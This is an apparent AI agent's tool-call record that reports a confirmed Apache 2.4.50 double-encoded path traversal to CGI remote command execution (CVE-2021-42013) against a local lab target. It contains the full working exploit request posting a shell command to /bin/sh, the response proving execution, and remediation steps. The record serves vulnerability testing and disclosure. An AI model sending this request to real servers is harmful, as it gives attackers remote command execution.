# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"上报已确认的 Apache 2.4.50 路径穿越 RCE 风险","directly_call_tool_name":"cybersecurity-risk","directly_call_tool_params":{"evidence":"响应体返回 daemon 用户 id 输出，证明任意命令执行。","parameter":"URL path /cgi-bin/.%%32%65/...","payload":"echo Content-Type: text/plain; echo; id","reproduction":"POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1，Host: 127.0.0.1:32935，Content-Type: application/x-www-form-urlencoded，请求体 `echo Content-Type: text/plain; echo; id`；响应 200 且返回 `uid=1(daemon) gid=1(daemon) groups=1(daemon)`。对照：单层编码 /.%2e/.%2e/etc/passwd 返回 400，双重编码读 /etc/passwd 返回 403。","request":"POST /cgi-bin/.%%32%65/.%%32%65/.%%32%65/.%%32%65/bin/sh HTTP/1.1\r\nHost: 127.0.0.1:32935\r\nUser-Agent: curl/7.68.0\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 25\r\nConnection: close\r\n\r\necho Content-Type: text/plain; echo; id","response":"HTTP/1.1 200 OK\r\nDate: Tue, 01 Dec 2026 03:34:47 GMT\r\nServer: Apache/2.4.50 (Unix)\r\nConnection: close\r\nContent-Type: text/plain\r\nContent-Length: 45\r\n\r\nuid=1(daemon) gid=1(daemon) groups=1(daemon)","severity":"critical","solution":"升级 Apache HTTP Server 至 2.4.51 或更高版本；禁用不必要的 mod_cgi/cgid；对 \u003cDirectory /\u003e 保持 Require all denied 并避免 Alias 到根路径。","summary":"Apache/2.4.50 (Unix) 对 %%32%65 双重编码路径规范化不完整，攻击者可穿越 DocumentRoot 到达 /bin/sh 并以 daemon 身份执行任意命令，进而读取服务器文件（含 flag）。","target":"http://127.0.0.1:32935/","title":"Apache 2.4.50 双重编码路径穿越导致 CGI 远程命令执行 (CVE-2021-42013) / Apache 2.4.50 double-encoded path traversal to CGI RCE","type":"rce"},"identifier":"report_cve_2021_42013_rce"}
```

